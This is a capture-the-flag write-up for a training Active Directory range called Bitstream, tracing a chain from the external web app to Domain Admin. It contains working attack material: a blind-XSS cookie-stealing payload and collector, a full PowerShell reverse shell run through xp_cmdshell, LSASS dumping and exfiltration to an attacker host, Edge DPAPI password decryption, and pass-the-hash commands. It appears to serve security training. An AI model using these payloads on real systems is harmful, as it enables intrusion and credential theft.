---
title: "HackSmarter: Bitstream Range"
categories: ctf
tags: [active-directory, idor, blind-xss, mssql, godpotato, seimpersonate, kerberoast, dpapi, pass-the-hash, backup-operators]
ctf:
  platform: HackSmarter
  machine: Bitstream Range
  os: Active Directory
  foothold: blind XSS and IDOR on the external web app
  privesc: Backup Operators DC hive dump and pass-the-hash to Domain Admin
summary: >-
  BitStream is a cloud storage provider with a segmented Active Directory environment (bitstream.hsm). This range chains a full compromise of that environment: a blind XSS and IDOR flaw on the external web app yields SQL credentials, an MSSQL server gives code execution and then SYSTEM via GodPotato, credential dumping and Kerberoasting move us laterally across a workstation, DPAPI decryption of saved Edge passwords recovers another user, and an ACL abuse plus a hardcoded backup-service credential finally lands Domain Admin through the Backup Operators group.
---


* TOC
{:toc}

## Attack path overview

The full chain across the range is:

1. **Initial foothold (web app):** a blind XSS payload on the quote form steals an admin session; an IDOR in the messaging feature then leaks `sql_svc` credentials.
2. **Internal access (MSSQL):** authenticate to the SQL server with the recovered credentials and enable `xp_cmdshell` for RCE as `nt service\mssqlserver`.
3. **Privilege escalation (SQL to SYSTEM):** abuse `SeImpersonatePrivilege` with GodPotato to run as SYSTEM, then dump LSASS to recover local user `bob`'s hash.
4. **Lateral movement (bob to workstation):** crack bob's hash, Kerberoast the domain to find `eddie`, crack eddie's TGS, and RDP into the workstation as eddie.
5. **Credential hunting (Edge):** decrypt Microsoft Edge saved passwords via DPAPI to recover `luisa`.
6. **AD enumeration (luisa):** luisa holds a writable DACL over `james`, so reset james' password.
7. **Credential discovery (scripts share):** as james, read a backup script on the file share that hardcodes `svc_backup`.
8. **Domain compromise (Backup Operators):** svc_backup is a Backup Operator, so dump the DC hives and pass-the-hash as Administrator for a Domain Admin shell.

We have been given VPN access to the Active Directory environment, with the external web server reachable at `10.0.0.5`.

## Web server

The web server sits on the external network, so compromising it is our route to pivot internally.

![network view of the Bitstream environment](/assets/img/hacksmarter-bitstream-range/01.png)

### Enumeration

Browsing the site, we find a landing page for a B2B SaaS storage product:

![BitStream landing page](/assets/img/hacksmarter-bitstream-range/02.png)

There is an employee login page:

![employee login page](/assets/img/hacksmarter-bitstream-range/03.png)

The login handles errors properly, with no username or password enumeration available:

![login error handling with no user enumeration](/assets/img/hacksmarter-bitstream-range/04.png)

A "Get a Quote" page presents an interactive form. Intercepting its submission does not reveal anything useful on its own:

![get a quote form](/assets/img/hacksmarter-bitstream-range/05.png)

The features page mentions an admin console, which is worth keeping in mind:

![features page referencing an admin console](/assets/img/hacksmarter-bitstream-range/06.png)

### Blind XSS on the quote form

The quote form looks like a good candidate for a blind XSS, since submissions are likely reviewed by a back-office user. First we determine the correct VPN-facing callback IP:

```bash
ip route get 10.0.0.5
# 10.0.0.5 via 192.168.211.1 dev tun0 src 192.168.211.2
```

Our callback IP is `192.168.211.2`. We stand up a PHP listener to catch callbacks:

```bash
cd /tmp && php -S 0.0.0.0:9999
```

`index.php` logs any cookies sent to it:

```php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```

An initial `script.js` reports back the bot's current URL:

```javascript
new Image().src='http://192.168.211.2:9999/?url='+btoa(document.location.href)
```

Raw `<script src>` tags are stripped, so we inject via an `img onerror` handler that loads our script dynamically:

```bash
curl -X POST http://10.0.0.5/quote \
  -d "name=test&email=test@test.com&message=<img src=x onerror=\"var s=document.createElement('script');s.src='http://192.168.211.2:9999/script.js';document.head.appendChild(s)\">"
```

The PHP server receives the base64-encoded URL of the page the bot is viewing:

```
GET /?url=aHR0cDovL2xvY2FsaG9zdC9BZG1pblBhbmVs
```

Decoding it reveals the admin panel:

```bash
echo "aHR0cDovL2xvY2FsaG9zdC9BZG1pblBhbmVs" | base64 -d
# http://localhost/AdminPanel
```

We update `script.js` to exfiltrate the bot's session cookie instead:

```javascript
new Image().src='http://192.168.211.2:9999/?c='+document.cookie
```

The PHP server receives the session cookie:

```
GET /?c=session_id=aafe2cd1-2714-4668-8ef9-65d017d16e9f
```

Replaying that cookie against the admin panel hijacks the session:

```bash
curl -s http://10.0.0.5/AdminPanel \
  -H "Cookie: session_id=aafe2cd1-2714-4668-8ef9-65d017d16e9f"
```

We are now authenticated as joey, with access to the internal **AdminPanel** and the flag held in the internal messages:

![authenticated AdminPanel as joey](/assets/img/hacksmarter-bitstream-range/07.png)

### IDOR via messages

As joey, each message in the inbox is indexed by a single number in the URL, running from 1 to 30. Walking that sequence is a classic IDOR: message 27 is not joey's, and it exposes a username and password for the `sql_svc` account.

![IDOR exposing sql_svc credentials in message 27](/assets/img/hacksmarter-bitstream-range/08.png)

## SQL server

With the `sql_svc` credentials from the IDOR, we pivot to the SQL server.

![pivot to the SQL server](/assets/img/hacksmarter-bitstream-range/09.png)

Authenticating with SQL auth, we enable `xp_cmdshell` and confirm command execution:

```sql
-- Enable advanced options
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
-- Enable xp_cmdshell
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
-- Test command execution
EXEC xp_cmdshell 'whoami';
```

We upgrade to an interactive shell with a PowerShell reverse shell through `xp_cmdshell`:

```sql
EXEC xp_cmdshell 'powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient(''192.168.211.2'',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + ''PS '' + (pwd).Path + ''> '';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"';
```

![powershell reverse shell payload via xp_cmdshell](/assets/img/hacksmarter-bitstream-range/10.png)

The reverse shell lands:

![reverse shell established on the SQL server](/assets/img/hacksmarter-bitstream-range/11.png)

We have a PowerShell shell as `nt service\mssqlserver` with **SeImpersonatePrivilege** enabled.

### SYSTEM and LSASS dump with GodPotato and Nanodump

`SeImpersonatePrivilege` lets us escalate to SYSTEM with GodPotato, which we use to dump LSASS with [nanodump](https://github.com/fortra/nanodump) (prebuilt binaries live in the repo's `dist/` folder).

Download nanodump to the target:

```powershell
Invoke-WebRequest -Uri http://ATTACKER_IP:9999/nanodump.x64.exe -OutFile C:\Users\Public\nd.exe
```

Dump LSASS as SYSTEM through GodPotato, writing a dump with a valid signature:

```powershell
C:\Users\Public\gp.exe -cmd "cmd /c C:\Users\Public\nd.exe --write C:\Users\Public\lsass.dmp --valid"
```

Transfer the dump back to Kali over TCP:

```bash
# Kali
nc -lvnp 6666 > /tmp/lsass.dmp
```

```powershell
# Target
$f = [IO.File]::ReadAllBytes("C:\Users\Public\lsass.dmp")
$c = New-Object Net.Sockets.TcpClient("ATTACKER_IP",6666)
$s = $c.GetStream()
$s.Write($f,0,$f.Length)
$s.Flush()
$c.Close()
```

Parse it on Kali:

```bash
pypykatz lsa minidump /tmp/lsass.dmp
```

![pypykatz output from the LSASS dump](/assets/img/hacksmarter-bitstream-range/12.png)

The recovered NT hash for local user `bob` cracks trivially in hashcat, giving bob's password:

```
bob:REDACTED
```

## Workstation

With bob's credentials in hand, we look for a way onto the workstation.

![workstation target](/assets/img/hacksmarter-bitstream-range/13.png)

### Kerberoast to eddie

Authenticated as bob, we Kerberoast the domain and find a service account, `eddie`, with the SPN `HTTP/intranet.bitstream.hsm`. Cracking eddie's TGS recovers his password, and eddie can RDP into the workstation:

```
eddie:REDACTED
```

### Edge saved credentials via DPAPI

With an interactive session on the workstation as eddie, we extract plaintext credentials from Microsoft Edge's password manager. Edge stores a per-user AES key (protected with DPAPI) in `Local State`, and the password blobs in a SQLite `Login Data` database. Decrypting them requires the target user's plaintext password and SID.

Locate the two files:

```
%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data
%LOCALAPPDATA%\Microsoft\Edge\User Data\Local State
```

Transfer both to the attack machine:

```powershell
curl.exe -F "files=@'C:\Users\<user>\AppData\Local\Microsoft\Edge\User Data\Default\Login Data'" http://ATTACKER_IP:9999/upload
curl.exe -F "files=@'C:\Users\<user>\AppData\Local\Microsoft\Edge\User Data\Local State'" http://ATTACKER_IP:9999/upload
```

Extract the DPAPI masterkey using eddie's password and SID:

```bash
impacket-dpapi masterkey -file <GUID_FILE> -password <USER_PASSWORD> -sid <USER_SID>
```

Decrypt the AES key from `Local State` and use it to decrypt the password blob. Edge v10 blobs use AES-256-GCM:

```python
import sqlite3, json, base64
from Crypto.Cipher import AES
from impacket.dpapi import DPAPI_BLOB

with open('Local State', 'r') as f:
    local_state = json.load(f)

encrypted_key = base64.b64decode(local_state['os_crypt']['encrypted_key'])[5:]
masterkey = bytes.fromhex('<MASTERKEY_HEX>')
aes_key = DPAPI_BLOB(encrypted_key).decrypt(masterkey)

db = sqlite3.connect('Login Data')
c = db.cursor()
c.execute("SELECT password_value FROM logins WHERE username_value='<TARGET_USER>'")
blob = c.fetchone()[0][3:]  # strip v10 prefix

cipher = AES.new(aes_key, AES.MODE_GCM, nonce=blob[0:12])
print(cipher.decrypt_and_verify(blob[12:-16], blob[-16:]).decode())
```

The saved entry is `luisa@bitstream.hsm` for `https://gitlab.hsm`, and decrypting it yields luisa's password:

![recovered luisa credentials from Edge history](/assets/img/hacksmarter-bitstream-range/14.png)

```
luisa:REDACTED
```

## File share

### AD enumeration as luisa

Using [bloodyAD](https://github.com/CravateRouge/bloodyAD) to enumerate luisa's ACLs, we find she has a writable DACL (effectively WRITE / OWNER) over the user `james`. We abuse that to reset james' password through bloodyAD.

### Credential discovery on the Scripts share

As james, we can now read the `Scripts` share on the file server (`10.0.1.5`). It contains `Automated-AD-Backup.ps1`, which hardcodes credentials for a backup service account:

```
svc_backup:REDACTED
```

### Domain compromise via Backup Operators

`svc_backup` is a member of both **Backup Operators** and **Remote Management Users**. The remote-management membership lets us Evil-WinRM onto the domain controller, and Backup Operators grants the privilege to read the registry hives. We save the SAM and SYSTEM hives from the DC and parse them offline:

```bash
impacket-secretsdump LOCAL -sam SAM -system SYSTEM
```

This recovers the local Administrator NT hash, which we pass-the-hash to obtain a Domain Admin shell on the domain controller, completing the range.

```bash
impacket-wmiexec -hashes :<NT_HASH_...[truncated]> Administrator@<DC_IP>
```

## References

- [ligolo-ng / tunneling and pivoting (HackTricks)](https://book.hacktricks.xyz/generic-methodologies-and-resources/tunneling-and-port-forwarding)
- [GodPotato (SeImpersonatePrivilege abuse)](https://github.com/BeichenDream/GodPotato)
- [The Hacker Recipes: Kerberoast](https://www.thehacker.recipes/ad/movement/kerberos/kerberoast)
- [The Hacker Recipes: Backup Operators to Domain Admin](https://www.thehacker.recipes/ad/movement/builtins/backup-operators)
